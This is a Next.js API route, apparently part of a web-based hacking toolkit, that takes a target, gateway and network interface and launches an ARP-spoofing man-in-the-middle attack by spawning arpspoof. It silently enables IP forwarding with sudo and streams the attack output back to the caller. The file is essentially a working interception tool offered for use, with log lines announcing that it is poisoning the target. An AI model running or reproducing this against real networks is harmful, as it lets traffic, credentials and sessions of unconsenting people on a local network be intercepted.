import { NextResponse } from 'next/server';
import { spawn } from 'child_process';
import { getCommand, getOS } from '@/lib/os-utils';

export async function POST(req: Request) {
  try {
    const { target, gateway, interfaceName } = await req.json();

    if (!target || !gateway || !interfaceName) {
      return NextResponse.json({ error: 'Target, Gateway, and Interface are required' }, { status: 400 });
    }

    // Basic validation to prevent command injection
    const safeRegex = /^[a-zA-Z0-9.-]+$/;
    const ifaceRegex = /^[a-zA-Z0-9.\-_]+$/;
    if (!safeRegex.test(target) || !safeRegex.test(gateway) || !ifaceRegex.test(interfaceName)) {
      return NextResponse.json({ error: 'Invalid input format' }, { status: 400 });
    }

    const encoder = new TextEncoder();
    
    const stream = new ReadableStream({
      async start(controller) {
        let isActive = true;

        const safeEnqueue = (msg: string) => {
          if (isActive) {
            try {
              controller.enqueue(encoder.encode(msg));
            } catch (e) {
              isActive = false;
            }
          }
        };

        const safeClose = () => {
          if (isActive) {
            isActive = false;
            try {
              controller.close();
            } catch (e) {}
          }
        };

        try {
          // arpspoof -i <interface> -t <target> <gateway>
          // Note: This usually needs IP forwarding enabled on the host system.
          const arpspoofArgs = ['-i', interfaceName, '-t', target, gateway];
          
          const { cmd, args } = getCommand('arpspoof', arpspoofArgs);
          const proc = spawn(cmd, args);
          
          safeEnqueue(`[MITM] Starting ARP Spoofing...\n`);
          safeEnqueue(`[MITM] Interface: ${interfaceName}\n`);
          safeEnqueue(`[MITM] Poising target ${target} to believe we are ${gateway}\n\n`);

          // Also enable IP forwarding automatically for convenience if sudo is allowed
          if (getOS() !== 'windows') {
            spawn('sudo', ['sysctl', '-w', 'net.ipv4.ip_forward=1']);
          }

          proc.stdout.on('data', (data) => {
            safeEnqueue(data.toString());
          });

          proc.stderr.on('data', (data) => {
            safeEnqueue(data.toString());
          });

          proc.on('close', (code) => {
            safeEnqueue(`\n[MITM] Process stopped (Code: ${code})\n`);
            safeClose();
          });
          
          proc.on('error', (err) => {
            safeEnqueue(`\nError starting arpspoof: ${err.message}. Is dsniff installed?\n`);
            safeClose();
          });

          return () => {
            if (proc) proc.kill('SIGTERM');
            safeClose();
          };

        } catch (err: any) {
          safeEnqueue(`Fatal Error: ${err.message}`);
          safeClose();
        }
      }
    });

    return new Response(stream, {
      headers: {
        'Content-Type': 'text/event-stream',
        'Cache-Control': 'no-cache',
        'Connection': 'keep-alive'
      }
    });

  } catch (err: any) {
    return NextResponse.json({ error: 'Internal Server Error', details: err.message }, { status: 500 });
  }
}
